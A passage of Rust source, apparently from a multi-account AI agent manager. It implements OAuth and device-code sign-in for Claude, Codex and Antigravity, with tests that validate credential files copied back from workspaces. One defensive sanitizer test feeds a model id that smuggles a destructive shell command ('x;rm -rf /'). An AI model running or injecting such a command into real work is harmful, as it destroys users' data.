        let pty_id = pty.get("id").and_then(|i| i.as_str()).ok_or_else(|| anyhow!(said!("the sign-in terminal was not created")))?.to_string();
        { let (s2, pr, d, p) = (self.clone(), project.to_string(), dir.clone(), pty_id.clone()); tokio::spawn(async move { s2.agy_login_watch(pr, d, p).await; }); }
        // the "Select login method" menu → Enter (the first item is Google OAuth) → the link in the
        // terminal text
        let mut url: Option<String> = None; let mut pressed = false;
        for _ in 0..40 {
            tokio::time::sleep(std::time::Duration::from_millis(700)).await;
            let text = client.get(&format!("/v1/ptys/{pty_id}/text")).await.ok().and_then(|v| v.get("text").and_then(|t| t.as_str()).map(str::to_string)).unwrap_or_default();
            if !pressed && (text.contains("Select login method") || text.contains("Google OAuth")) { let _ = client.post(&format!("/v1/ptys/{pty_id}/input"), &json!({ "data": "\r" })).await; pressed = true; continue }
            if let Some(u) = agy_link_from(&text) { url = Some(u); break }
            if text.contains("[exit:") { break }
        }
        let Some(url) = url else { let _ = client.delete(&format!("/v1/ptys/{pty_id}")).await; bail!(said!("agy did not print the sign-in link — check that Antigravity is installed in {project}")); };
        let state = rand_b64(24);
        self.oauth_pending_put(&state, json!({ "provider": "antigravity", "project": project, "pty": pty_id, "dir": dir, "at": stamp }))?;
        Ok(json!({ "provider": "antigravity", "state": state, "url": url, "flow": "code", "hint": "agy-code", "pty": pty_id, "project": project }))
    }

    /// Authorization code from the Google page → into the hidden agy terminal; wait for the watcher to import the
    /// account (up to 2 minutes).
    pub async fn oauth_finish_agy(&self, p: &Value, state: &str, code: &str) -> Result<Account> {
        let project = p.get("project").and_then(|v| v.as_str()).unwrap_or("").to_string();
        let pty = p.get("pty").and_then(|v| v.as_str()).unwrap_or("").to_string();
        let code = code.trim();
        // the callback address can be pasted from the page too — then take the
        // code from it
        let code = if code.starts_with("http") { parse_callback_input(code, state).map(|(c, _)| c).unwrap_or_else(|_| code.to_string()) } else { code.to_string() };
        if code.is_empty() { bail!(said!("paste the authorization code from the Google page")); }
        let client = self.agentd_client(&project).await?;
        let st = client.get(&format!("/v1/ptys/{pty}")).await.map_err(|_| anyhow!(said!("the sign-in terminal is already closed — get the link again")))?;
        if st.get("alive").and_then(|a| a.as_bool()) == Some(false) { bail!(said!("the sign-in terminal is already closed — get the link again")); }
        client.post(&format!("/v1/ptys/{pty}/input"), &json!({ "data": format!("{code}\r") })).await?;
        let key = format!("accounts.agylogin.{pty}");
        for _ in 0..40 {
            tokio::time::sleep(std::time::Duration::from_secs(3)).await;
            let v = self.store.get_kv(&key)?.unwrap_or(json!({}));
            match v.get("status").and_then(|s| s.as_str()).unwrap_or("waiting") {
                "done" => { self.oauth_pending_remove(state)?; let id = v.get("account").and_then(|a| a.as_str()).unwrap_or("").to_string(); return self.account(&id); }
                "error" => { self.oauth_pending_remove(state)?; bail!(said!("sign-in import: {}", v.get("error").and_then(|e| e.as_str()).unwrap_or(t!("error")))); }
                "cancelled" | "timeout" => { self.oauth_pending_remove(state)?; bail!(said!("the sign-in failed (the terminal was closed or the time ran out) — get the link again")); }
                _ => {}
            }
        }
        bail!(said!("the sign-in was not confirmed in 2 minutes — check the code and try again"))
    }

    /// The same, marked "for the gate": the result goes not into a core account but as a sign-in file into the LLM proxy of the
    /// `gate` app (gateauth.rs).
    pub async fn oauth_start_for(&self, provider: &str, gate: Option<&str>) -> Result<Value> {
        match provider {
            "codex-oauth" | "claude-oauth" => {
                let verifier = rand_b64(32); let state = rand_b64(24);
                self.oauth_pending_put(&state, json!({ "provider": provider, "verifier": verifier, "at": now_secs(), "gate": gate }))?;
                let (url, cb) = if provider == "codex-oauth" { (codex_authorize_url(&verifier, &state), CODEX_OAUTH_REDIRECT) } else { (claude_authorize_url_cb(&verifier, &state), CLAUDE_CB_REDIRECT) };
                Ok(json!({ "provider": provider, "state": state, "url": url, "flow": "callback", "callback": cb, "hint": "redirect_url" }))
            }
            "claude" => {
                let verifier = rand_b64(32); let state = rand_b64(24);
                self.oauth_pending_put(&state, json!({ "provider": "claude", "verifier": verifier, "at": now_secs(), "gate": gate }))?;
                Ok(json!({ "provider": "claude", "state": state, "url": oauth_authorize_url(&verifier, &state), "hint": "code#state" }))
            }
            "codex" => {
                let http = reqwest::Client::builder().timeout(std::time::Duration::from_secs(30)).build()?;
                let resp = http.post(CODEX_DEVICE_USERCODE_URL).json(&json!({ "client_id": CODEX_CLIENT_ID })).header("Accept", "application/json").send().await.map_err(|e| anyhow!(said!("auth.openai.com is unavailable: {e}")))?;
                let status = resp.status().as_u16(); let text = resp.text().await.unwrap_or_default();
                if !(200..300).contains(&status) { bail!(said!("device code: {status} — {}", text.chars().take(200).collect::<String>())); }
                let v: Value = serde_json::from_str(&text).map_err(|e| anyhow!(said!("the device auth answer is not JSON: {e}")))?;
                let device_auth_id = v.get("device_auth_id").and_then(|x| x.as_str()).unwrap_or("").to_string();
                let user_code = v.get("user_code").and_then(|x| x.as_str()).or_else(|| v.get("usercode").and_then(|x| x.as_str())).unwrap_or("").to_string();
                if device_auth_id.is_empty() || user_code.is_empty() { bail!(said!("auth.openai.com did not return a device code")); }
                let interval = v.get("interval").and_then(|i| i.as_u64().or_else(|| i.as_str().and_then(|s| s.parse().ok()))).filter(|i| *i > 0).unwrap_or(5);
                let state = rand_b64(24); let at = now_secs();
                self.oauth_pending_put(&state, json!({ "provider": "codex", "device_auth_id": device_auth_id, "user_code": user_code, "interval": interval, "at": at, "gate": gate }))?;
                Ok(json!({ "provider": "codex", "state": state, "url": CODEX_DEVICE_VERIFY_URL, "user_code": user_code, "interval": interval, "expires_in": CODEX_DEVICE_TTL, "hint": "device" }))
            }
            other => bail!(said!("sign-in by link: claude | codex | claude-oauth | codex-oauth, got {other}")),
        }
    }

    /// Pending sign-in by state (provider, gate, …) — if not older than `OAUTH_PENDING_TTL_SECS`.
    pub fn oauth_pending(&self, state: &str) -> Result<Option<Value>> {
        self.oauth_pending_change(|m| (m.get(state).cloned(), false))
    }

    /// One Codex device-code poll: `Wait` — not confirmed, `Done(tok)` — tokens (pending removed), `Error` — expired or refused (pending
    /// removed).
    pub async fn codex_device_poll(&self, state: &str) -> Result<DevicePoll> {
        let Some(p) = self.oauth_pending(state)? else { return Ok(DevicePoll::Error(said!("state not found or out of date — get the link again").into())) };
        if p.get("provider").and_then(|v| v.as_str()) != Some("codex") { return Ok(DevicePoll::Wait); }
        let at = p.get("at").and_then(|v| v.as_u64()).unwrap_or(0);
        if now_secs().saturating_sub(at) > CODEX_DEVICE_TTL { self.oauth_pending_remove(state)?; return Ok(DevicePoll::Error(said!("the device code has expired — get a new one").into())); }
        let (device_auth_id, user_code) = (p.get("device_auth_id").and_then(|v| v.as_str()).unwrap_or("").to_string(), p.get("user_code").and_then(|v| v.as_str()).unwrap_or("").to_string());
        let http = reqwest::Client::builder().timeout(std::time::Duration::from_secs(30)).build()?;
        let resp = http.post(self.provider_url(CODEX_DEVICE_TOKEN_URL)).json(&json!({ "device_auth_id": device_auth_id, "user_code": user_code })).header("Accept", "application/json").send().await.map_err(|e| anyhow!(said!("auth.openai.com is unavailable: {e}")))?;
        let status = resp.status().as_u16(); let text = resp.text().await.unwrap_or_default();
        if status == 403 || status == 404 { return Ok(DevicePoll::Wait); }
        if !(200..300).contains(&status) { return Ok(DevicePoll::Error(format!("device auth: {status} — {}", text.chars().take(200).collect::<String>()))); }
        let v: Value = serde_json::from_str(&text).map_err(|e| anyhow!(said!("the device auth answer is not JSON: {e}")))?;
        let code = v.get("authorization_code").and_then(|x| x.as_str()).unwrap_or("");
        let verifier = v.get("code_verifier").and_then(|x| x.as_str()).unwrap_or("");
        if code.is_empty() || verifier.is_empty() { return Ok(DevicePoll::Error(said!("auth.openai.com did not return authorization_code").into())); }
        let form = [("grant_type", "authorization_code"), ("client_id", CODEX_CLIENT_ID), ("code", code), ("redirect_uri", CODEX_DEVICE_REDIRECT), ("code_verifier", verifier)];
        let resp = http.post(self.provider_url(CODEX_TOKEN_URL)).form(&form).header("Accept", "application/json").send().await.map_err(|e| anyhow!(said!("auth.openai.com is unavailable: {e}")))?;
        let status = resp.status().as_u16(); let text = resp.text().await.unwrap_or_default();
        if status != 200 { self.oauth_pending_remove(state)?; return Ok(DevicePoll::Error(said!("the exchange of the code for tokens: {status} — {}", text.chars().take(300).collect::<String>()).into())); }
        let tok: Value = serde_json::from_str(&text).map_err(|e| anyhow!(said!("the token endpoint's answer is not JSON: {e}")))?;
        self.oauth_pending_remove(state)?;
        Ok(DevicePoll::Done(tok))
    }

    /// Sign-in by link state (Codex, a core account): `wait` — not confirmed yet, `ok` — the account is created, `error` — expired or
    /// refused.
    pub async fn oauth_status(&self, state: &str) -> Result<Value> {
        match self.codex_device_poll(state).await? {
            DevicePoll::Wait => Ok(json!({ "status": "wait" })),
            DevicePoll::Error(e) => Ok(json!({ "status": "error", "error": e })),
            DevicePoll::Done(tok) => {
                let (auth_json, email, plan) = codex_auth_json(&tok, now_secs())?;
                let label = codex_label(email.as_deref(), plan.as_deref()).unwrap_or_else(|| t!("codex · OAuth sign-in").into());
                let identity = tok.get("id_token").and_then(Value::as_str).and_then(codex_identity);
                let a = self.account_sign_in(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label, env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), auth_json)]) }, identity, None, false)?;
                Ok(json!({ "status": "ok", "account": a.public(), "renewed": a.renewed }))
            }
        }
    }

    /// Exchange of the code for tokens on a pending sign-in: Claude from the page (`code#state`), Claude/Codex by OAuth
    /// link (the address from the browser). Returns (token provider: claude | codex, the token endpoint answer); pending
    /// is removed. The pending sign-in is the one named by the state the pasted input carries itself: the owner may
    /// paste the address of an earlier link than the latest, whose verifier is still kept; `state` — the one the page
    /// sent — counts only for an input without one. An unknown state, or one older than `OAUTH_PENDING_TTL_SECS`, is an
    /// outdated or used link.
    pub async fn oauth_exchange(&self, state: &str, raw: &str) -> Result<(String, Value)> {
        let (code, own) = parse_callback_input(raw, state)?;
        let p =self.oauth_pending(&own)?.ok_or_else(|| anyhow!(said!("the link has expired or was already used — get a new one")))?;
        // the flow the page started — a core account or the proxy of a gate app — decides where the sign-in goes: an
        // address of a sign-in started for the other one is not taken over
        if own != state.trim() {
            let started = self.oauth_pending(state.trim())?.and_then(|e| e.get("gate").cloned()).unwrap_or(Value::Null);
            if p.get("gate").cloned().unwrap_or(Value::Null) != started { bail!(said!("this address is from a sign-in begun elsewhere — get a new link here")); }
        }
        let provider = p.get("provider").and_then(|v| v.as_str()).unwrap_or("claude").to_string();
        let verifier = p.get("verifier").and_then(|v| v.as_str()).map(str::to_string).ok_or_else(|| anyhow!(said!("this sign-in waits for a device code, not an address")))?;
        let state = own;
        // claimed for the time of its exchange: a second paste meanwhile would send the same code again, and a provider
        // may revoke what it issued for a code used twice
        self.oauth_pending_claim(&state)?;
        let out = self.oauth_exchange_claimed(&state, &provider, &code, &verifier).await;
        match &out {
            Ok(_) => self.oauth_pending_remove(&state)?,
            Err(_) => { if let Err(e) = self.oauth_pending_unclaim(&state) { tracing::warn!("sign-in by link: the mark of the exchange was not taken off: {e:#}"); } }
        }
        out
    }

    /// Claim pending sign-in `state` for its exchange: an error when it is gone (outdated or used) or another exchange of
    /// it is under way; a claim older than `OAUTH_CLAIM_SECS` is taken for an exchange that never finished.
    fn oauth_pending_claim(&self, state: &str) -> Result<()> {
        let now = now_secs();
        self.oauth_pending_change(|m| match m.get_mut(state).and_then(Value::as_object_mut) {
            None => (Err(anyhow!(said!("the link has expired or was already used — get a new one"))), false),
            Some(e) if e.get("claimed").and_then(Value::as_u64).is_some_and(|at| now.saturating_sub(at) < OAUTH_CLAIM_SECS) => (Err(anyhow!(said!("this sign-in is already being finished — wait"))), false),
            Some(e) => { e.insert("claimed".into(), json!(now)); (Ok(()), true) }
        })?
    }

    /// The exchange of pending sign-in `state` failed: the owner may paste again.
    fn oauth_pending_unclaim(&self, state: &str) -> Result<()> {
        self.oauth_pending_change(|m| { let had = m.get_mut(state).and_then(Value::as_object_mut).and_then(|e| e.remove("claimed")).is_some(); ((), had) })
    }

    /// The token request of a claimed pending sign-in (`oauth_exchange`).
    async fn oauth_exchange_claimed(&self, state: &str, provider: &str, code: &str, verifier: &str) -> Result<(String, Value)> {
        let http = reqwest::Client::builder().timeout(std::time::Duration::from_secs(30)).build()?;
        let (kind, status, text) = match provider {
            "codex-oauth" => {
                let form = [("grant_type", "authorization_code"), ("client_id", CODEX_CLIENT_ID), ("code", code), ("redirect_uri", CODEX_OAUTH_REDIRECT), ("code_verifier", verifier)];
                let resp = http.post(self.provider_url(CODEX_TOKEN_URL)).form(&form).header("Accept", "application/json").send().await.map_err(|e| anyhow!(said!("auth.openai.com is unavailable: {e}")))?;
                ("codex", resp.status().as_u16(), resp.text().await.unwrap_or_default())
            }
            _ => {
                let redirect = if provider == "claude-oauth" { CLAUDE_CB_REDIRECT } else { CLAUDE_MANUAL_REDIRECT };
                let body = json!({ "grant_type": "authorization_code", "code": code, "state": state, "redirect_uri": redirect, "client_id": CLAUDE_CLIENT_ID, "code_verifier": verifier });
                let resp = http.post(self.provider_url(CLAUDE_TOKEN_URL)).json(&body).send().await.map_err(|e| anyhow!(said!("platform.claude.com is unavailable: {e}")))?;
                ("claude", resp.status().as_u16(), resp.text().await.unwrap_or_default())
            }
        };
        if status != 200 { bail!(said!("the exchange of the code for a token: {status} — {}", text.chars().take(300).collect::<String>())); }
        let tok: Value = serde_json::from_str(&text).map_err(|e| anyhow!(said!("the token endpoint's answer is not JSON: {e}")))?;
        Ok((kind.to_string(), tok))
    }

    pub async fn oauth_finish(&self, f: OauthFinish) -> Result<Account> {
        if let Some(p) = self.oauth_pending(&f.state)? { if p.get("provider").and_then(|v| v.as_str()) == Some("antigravity") { return self.oauth_finish_agy(&p, &f.state, &f.code).await; } }
        let (kind, tok) = self.oauth_exchange(&f.state, &f.code).await?;
        let given = f.label.filter(|l| !l.trim().is_empty());
        let label_given = given.is_some();
        if kind == "codex" {
            let (auth_json, email, plan) = codex_auth_json(&tok, now_secs())?;
            let label = given.unwrap_or_else(|| codex_label(email.as_deref(), plan.as_deref()).unwrap_or_else(|| t!("codex · OAuth sign-in").into()));
            let identity = tok.get("id_token").and_then(Value::as_str).and_then(codex_identity);
            return self.account_sign_in(AccountCreate { provider: "codex".into(), kind: "subscription".into(), label, env: HashMap::new(), files: HashMap::from([("auth.json".to_string(), auth_json)]) }, identity, None, label_given);
        }
        // the profile of the new token names the plan (and the account, where the token answer did not)
        let profile = match tok.get("access_token").and_then(Value::as_str) { Some(at) => self.claude_profile(at).await, None => None };
        let creds = credentials_from_token(&tok, profile.as_ref())?;
        let (identity, email) = claude_identity_of_answers(&tok, profile.as_ref());
        let plan = claude_plan(&tok, profile.as_ref()).0;
        let label = given.unwrap_or_else(|| match (email, plan) { (Some(e), Some(p)) => format!("claude · {e} ({p})"), (Some(e), None) => format!("claude · {e}"), _ => t!("claude · OAuth sign-in").into() });
        self.account_sign_in(AccountCreate { provider: "claude".into(), kind: "subscription".into(), label, env: HashMap::new(), files: HashMap::from([(".credentials.json".to_string(), creds)]) }, identity, None, label_given)
    }
}

#[cfg(test)]
mod oauth_tests {
    use super::*;
    #[test]
    fn oauth_links_and_callback_parsing() {
        let u = codex_authorize_url("v", "st");
        assert!(u.starts_with("https://auth.openai.com/oauth/authorize?client_id=app_EMoamEEZ73f0CkXaXp7hrann&response_type=code&redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fauth%2Fcallback&scope=openid+email+profile+offline_access&state=st&code_challenge="), "{u}");
        assert!(u.ends_with("&code_challenge_method=S256&prompt=login&id_token_add_organizations=true&codex_cli_simplified_flow=true"));
        let c = claude_authorize_url_cb("v", "st");
        assert!(c.contains("redirect_uri=http%3A%2F%2Flocalhost%3A54545%2Fcallback") && c.starts_with("https://claude.com/cai/oauth/authorize?code=true&client_id="), "{c}");
        assert_eq!(parse_callback_input("http://localhost:1455/auth/callback?code=abc&state=st", "st").unwrap(), ("abc".into(), "st".into()));
        // the state the address carries names the pending sign-in, whatever the page sent
        assert_eq!(parse_callback_input("http://localhost:1455/auth/callback?code=abc&state=other", "st").unwrap(), ("abc".into(), "other".into()));
        assert_eq!(parse_callback_input("http://localhost:1455/auth/callback?code=abc", "st").unwrap(), ("abc".into(), "st".into()));
        assert!(parse_callback_input("http://localhost:1455/auth/callback?error=access_denied", "st").is_err());
        assert_eq!(parse_callback_input("code123#st2", "st").unwrap(), ("code123".into(), "st2".into()));
        assert_eq!(parse_callback_input("bare", "st").unwrap(), ("bare".into(), "st".into()));
    }

    #[test]
    fn login_stamp_prefers_newer_copy() {
        assert_eq!(parse_rfc3339_utc("2026-09-30T10:20:30Z"), Some(1_790_763_630));
        assert_eq!(parse_rfc3339_utc("2026-09-30T10:20:30.123456+00:00"), Some(1_790_763_630));
        assert_eq!(parse_rfc3339_utc("2026-09-30T12:20:30+02:00"), Some(1_790_763_630));
        assert_eq!(parse_rfc3339_utc("yesterday"), None);
        assert_eq!(rfc3339_utc(1_790_763_630), "2026-09-30T10:20:30Z");
        let old = json!({ "tokens": { "access_token": "x" }, "last_refresh": "2026-09-29T22:07:37Z" });
        let newer = json!({ "tokens": { "access_token": "x" }, "last_refresh": "2026-10-09T21:22:00Z" });
        assert!(login_stamp("codex", &newer) > login_stamp("codex", &old));
        // without last_refresh the access token exp
        // decides
        let jwt = format!("h.{}.s", b64url(br#"{"exp":1791583657}"#));
        assert_eq!(login_stamp("codex", &json!({ "tokens": { "access_token": jwt } })), 1_791_583_657);
        assert_eq!(login_stamp("claude", &json!({ "claudeAiOauth": { "expiresAt": 1_791_583_657_000u64 } })), 1_791_583_657);
        assert_eq!(login_stamp("gate", &json!({})), 0);
    }

    #[test]
    fn codex_device_auth_json() {
        // an id_token with claims as at OpenAI: email +
        // https://api.openai.com/auth
        let payload = serde_json::to_vec(&json!({ "email": "u@example.com", "https://api.openai.com/auth": { "chatgpt_account_id": "acc-1", "chatgpt_plan_type": "plus" } })).unwrap();
        let jwt = format!("eyJhbGciOiJSUzI1NiJ9.{}.sig", b64url(&payload));
        let (email, acc, plan) = codex_id_claims(&jwt);
        assert_eq!((email.as_deref(), acc.as_deref(), plan.as_deref()), (Some("u@example.com"), Some("acc-1"), Some("plus")));
        let (auth, email, plan) = codex_auth_json(&json!({ "id_token": jwt, "access_token": "at", "refresh_token": "rt" }), 1_790_000_000).unwrap();
        let v: Value = serde_json::from_str(&auth).unwrap();
        assert_eq!(v["auth_mode"], "chatgpt"); assert!(v["OPENAI_API_KEY"].is_null());
        assert_eq!(v["tokens"]["access_token"], "at"); assert_eq!(v["tokens"]["account_id"], "acc-1"); assert!(v["tokens"]["id_token"].as_str().unwrap().starts_with("eyJ"));
        assert_eq!(v["last_refresh"], "2026-09-21T14:13:20Z"); assert_eq!(email.as_deref(), Some("u@example.com")); assert_eq!(plan.as_deref(), Some("plus"));
        assert_eq!(rfc3339_utc(0), "1970-01-01T00:00:00Z"); assert_eq!(rfc3339_utc(951_782_400), "2000-02-29T00:00:00Z");
        assert_eq!(b64url_decode("aGVsbG8").unwrap(), b"hello");
    }

    #[test]
    fn pkce_url_and_credentials() {
        assert_eq!(b64url(b"hello"), "aGVsbG8");
        let url = oauth_authorize_url("verifier-xyz", "st1");
        assert!(url.starts_with("https://claude.com/cai/oauth/authorize?code=true&client_id=9d1c250a-e61b-44d9-88ed-5944d1962f5e&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&scope=org%3Acreate_api_key+user%3Aprofile"), "{url}");
        assert!(url.contains("&code_challenge_method=S256&state=st1"));
        let c = credentials_from_token(&json!({ "access_token": "sk-ant-oat01-x", "refresh_token": "sk-ant-ort01-y", "expires_in": 3600, "scope": "user:inference user:profile" }), None).unwrap();
        let v: Value = serde_json::from_str(&c).unwrap();
        assert_eq!(v["claudeAiOauth"]["accessToken"], "sk-ant-oat01-x");
        assert_eq!(v["claudeAiOauth"]["scopes"][1], "user:profile");
        assert!(v["claudeAiOauth"]["expiresAt"].as_u64().unwrap() > 1_700_000_000_000);
    }
}

/// What the core takes back from a workspace — sign-in files, the Antigravity home archive, stamps and model ids — is
/// chosen by whoever holds that workspace.
#[cfg(test)]
pub(crate) mod copied_sign_in_tests {
    use super::*;

    const NOW: u64 = 1_790_763_630; // 2026-09-30T10:20:30Z

    fn jwt(payload: Value) -> String { format!("eyJhbGciOiJub25lIn0.{}.sig", b64url(&serde_json::to_vec(&payload).unwrap())) }
    fn claude_file(expires_s: u64) -> Value {
        json!({ "claudeAiOauth": { "accessToken": "at-invented", "refreshToken": "rt-invented", "expiresAt": expires_s * 1000, "scopes": ["user:inference"] } })
    }
    fn codex_file(account: &str, last_refresh: u64, exp: u64) -> Value {
        let id = jwt(json!({ "email": "u@example.com", "https://api.openai.com/auth": { "chatgpt_account_id": account } }));
        json!({ "auth_mode": "chatgpt", "OPENAI_API_KEY": null, "tokens": { "id_token": id, "access_token": jwt(json!({ "exp": exp })), "refresh_token": "rt-invented", "account_id": account }, "last_refresh": rfc3339_utc(last_refresh) })
    }
    fn refused(r: LoginCopy) -> bool { matches!(r, LoginCopy::Refused(_)) }

    #[test]
    fn a_sign_in_copy_of_a_wrong_shape_is_refused() {
        let stored = claude_file(NOW + 3600);
        let best = login_stamp("claude", &stored);
        let fresh = (NOW + 7200) * 1000;
        for bad in [
            json!([]), json!("x"), json!({}), json!({ "claudeAiOauth": "x" }),
            json!({ "claudeAiOauth": { "accessToken": "", "expiresAt": fresh } }),
            json!({ "claudeAiOauth": { "accessToken": 7, "expiresAt": fresh } }),
            json!({ "claudeAiOauth": { "accessToken": "a".repeat(20 << 10), "expiresAt": fresh } }),
            json!({ "claudeAiOauth": { "accessToken": "at", "refreshToken": ["x"], "expiresAt": fresh } }),
            json!({ "claudeAiOauth": { "accessToken": "at", "expiresAt": "soon" } }),
            json!({ "claudeAiOauth": { "accessToken": "at", "expiresAt": fresh, "scopes": "user:inference" } }),
        ] { assert!(refused(judge_login_copy("claude", &stored, best, &bad, NOW)), "{bad}"); }
        let stored = codex_file("acc-1", NOW - 3600, NOW + 600);
        let best = login_stamp("codex", &stored);
        let good = codex_file("acc-1", NOW - 60, NOW + 3000);
        let mut no_tokens = good.clone(); no_tokens["tokens"] = json!("x");
        let mut no_access = good.clone(); no_access["tokens"].as_object_mut().unwrap().remove("access_token");
        let mut id_number = good.clone(); id_number["tokens"]["id_token"] = json!(5);
        let mut long_account = good.clone(); long_account["tokens"]["account_id"] = json!("a".repeat(300));
        for bad in [no_tokens, no_access, id_number, long_account] { assert!(refused(judge_login_copy("codex", &stored, best, &bad, NOW)), "{bad}"); }
        // a provider without a rule takes nothing back
        assert!(refused(judge_login_copy("gate", &json!({}), 0, &json!({ "x": 1 }), NOW)));
        // unknown extra keys are left alone
        let mut extra = claude_file(NOW + 7200); extra["mcpOAuth"] = json!({ "srv": {} }); extra["claudeAiOauth"]["subscriptionType"] = json!("max");
        assert_eq!(judge_login_copy("claude", &claude_file(NOW + 3600), NOW + 3600, &extra, NOW), LoginCopy::Fresher(NOW + 7200));
    }

    #[test]
    fn a_sign_in_copy_with_an_unbelievable_stamp_is_refused() {
        let day = 86_400;
        let stored = claude_file(NOW + 3600);
        let best = login_stamp("claude", &stored);
        // a Claude token lives hours: an expiry within a week is believed, a later one could pin a planted copy over every
        // legitimate refresh until then
        assert_eq!(judge_login_copy("claude", &stored, best, &claude_file(NOW + 6 * day), NOW), LoginCopy::Fresher(NOW + 6 * day));
        for far in [8 * day, 30 * day, 399 * day, 401 * day] { assert!(refused(judge_login_copy("claude", &stored, best, &claude_file(NOW + far), NOW)), "{}", far / day); }
        assert!(refused(judge_login_copy("claude", &stored, best, &json!({ "claudeAiOauth": { "accessToken": "at", "expiresAt": u64::MAX } }), NOW)));
        let stored = codex_file("acc-1", NOW - 3600, NOW + 600);
        let best = login_stamp("codex", &stored);
        // last_refresh: clock skew is fine, an hour ahead is not; not a date — refused
        assert_eq!(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW + 300, NOW + 900), NOW), LoginCopy::Fresher(NOW + 900));
        assert!(refused(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW + 3600, NOW + 600), NOW)));
        let mut not_a_date = codex_file("acc-1", NOW, NOW + 600); not_a_date["last_refresh"] = json!("yesterday");
        assert!(refused(judge_login_copy("codex", &stored, best, &not_a_date, NOW)));
        // the exp of the access token: 60 days at most
        assert_eq!(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW - 60, NOW + 59 * day), NOW), LoginCopy::Fresher(NOW + 59 * day));
        for far in [61 * day, 399 * day, 401 * day] { assert!(refused(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW - 60, NOW + far), NOW)), "{}", far / day); }
        // a stored copy with such a stamp (taken before the checks) does not hold off later ones
        assert!(login_stamp_checked("codex", &codex_file("acc-1", NOW + 50 * 365 * day, NOW), NOW).is_err());
        assert_eq!(login_stamp_checked("codex", &stored, NOW), Ok(best));
    }

    #[test]
    fn a_codex_copy_of_another_chatgpt_account_or_with_a_key_is_refused() {
        let stored = codex_file("acc-1", NOW - 3600, NOW + 600);
        let best = login_stamp("codex", &stored);
        assert!(refused(judge_login_copy("codex", &stored, best, &codex_file("acc-2", NOW - 60, NOW + 3000), NOW)), "another account");
        // the account id dropped from both places: the stored one has it, the copy must too
        let mut dropped = codex_file("acc-1", NOW - 60, NOW + 3000);
        dropped["tokens"]["account_id"] = Value::Null; dropped["tokens"]["id_token"] = json!(jwt(json!({ "email": "u@example.com" })));
        assert!(refused(judge_login_copy("codex", &stored, best, &dropped, NOW)), "account id dropped");
        // an API key planted into a subscription sign-in
        let mut keyed = codex_file("acc-1", NOW - 60, NOW + 3000); keyed["OPENAI_API_KEY"] = json!("sk-invented");
        assert!(refused(judge_login_copy("codex", &stored, best, &keyed, NOW)), "API key");
        // a stored copy without an account id (an old import): the copy is judged by the other rules
        let mut bare = stored.clone(); bare["tokens"]["account_id"] = Value::Null; bare["tokens"]["id_token"] = json!(jwt(json!({})));
        assert_eq!(judge_login_copy("codex", &bare, best, &codex_file("acc-9", NOW - 60, NOW + 3000), NOW), LoginCopy::Fresher(NOW + 3000));
    }

    #[test]
    fn a_valid_fresher_copy_wins_and_an_older_one_is_left() {
        let stored = codex_file("acc-1", NOW - 3600, NOW + 600);
        let best = login_stamp("codex", &stored);
        assert_eq!(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW - 60, NOW + 3000), NOW), LoginCopy::Fresher(NOW + 3000));
        assert_eq!(judge_login_copy("codex", &stored, best, &codex_file("acc-1", NOW - 7200, NOW - 3000), NOW), LoginCopy::NotFresher);
        assert_eq!(judge_login_copy("codex", &stored, best, &stored, NOW), LoginCopy::NotFresher, "the same copy is not fresher");
        assert_eq!(judge_login_copy("claude", &claude_file(NOW + 3600), NOW + 3600, &claude_file(NOW + 1800), NOW), LoginCopy::NotFresher);
        // only the token files come back; config.toml stays as stored
        assert!(login_file_of("codex", "auth.json") && login_file_of("claude", ".credentials.json") && login_file_of("openai", "auth.json"));
        assert!(!login_file_of("codex", "config.toml") && !login_file_of("claude", "auth.json") && !login_file_of("antigravity", "home.tgz"));
    }

    #[test]
    fn stamps_and_model_ids_from_a_workspace_are_kept_within_bounds() {
        assert_eq!(stamp_from_workspace("1790763000.123456\n", NOW), 1_790_763_000);
        assert_eq!(stamp_from_workspace(&format!("{}\n", NOW + 500), NOW), NOW + 500, "clock skew");
        assert_eq!(stamp_from_workspace(&format!("{}.5\n", NOW + 700), NOW), 0, "past the skew — not believed");
        assert_eq!(stamp_from_workspace("99999999999999999999", NOW), 0);
        assert_eq!(stamp_from_workspace("", NOW), 0);
        let ids = vec!["gemini-3.1-pro-high".to_string(), "models/gemini:latest_v1.2".into(), "a b".into(), "x;rm -rf /".into(), "<img>".into(), "m".repeat(121), "m".repeat(120), String::new()];
        assert_eq!(sane_agy_models(ids), vec!["gemini-3.1-pro-high".to_string(), "models/gemini:latest_v1.2".into(), "m".repeat(120)]);
        assert_eq!(sane_agy_models((0..500).map(|i| format!("m{i}")).collect()).len(), 200);
    }

    #[test]
    fn handed_map_records_a_project_once_and_the_seed_reads_only_account_ids() {
        let mut m = Handed::new();
        assert!(handed_add(&mut m, "codex-1", "beta"));
        assert!(handed_add(&mut m, "codex-1", "alpha"));
        assert!(!handed_add(&mut m, "codex-1", "beta"), "already there");
        assert_eq!(m["codex-1"], vec!["alpha", "beta"]);
        let ids: HashSet<String> = ["codex-1".to_string(), "claude-2".to_string()].into();
        assert_eq!(handed_seen("claude-2\nnot-an-account\n../x\ncodex-1\ncodex-1\n", &ids), vec!["claude-2", "codex-1"]);
        assert!(handed_seen("", &ids).is_empty());
    }

    // ---- the Antigravity home archive ----

    enum Ent<'a> { File(&'a str, &'a [u8], u32), Link(tar::EntryType, &'a str, &'a str), Raw(&'a [u8], &'a [u8]), Dir(&'a str) }

    fn tgz(entries: &[Ent]) -> Vec<u8> {
        let mut b = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
        for e in entries {
            let mut h = tar::Header::new_gnu();
            h.set_mtime(1_790_000_000); h.set_uid(0); h.set_gid(0);
            match e {
                Ent::File(p, data, mode) => { h.set_entry_type(tar::EntryType::Regular); h.set_mode(*mode); h.set_size(data.len() as u64); b.append_data(&mut h, p, *data).unwrap(); }
                Ent::Dir(p) => { h.set_entry_type(tar::EntryType::Directory); h.set_mode(0o755); h.set_size(0); b.append_data(&mut h, p, std::io::empty()).unwrap(); }
                Ent::Link(kind, p, target) => { h.set_entry_type(*kind); h.set_mode(0o777); h.set_size(0); b.append_link(&mut h, p, target).unwrap(); }
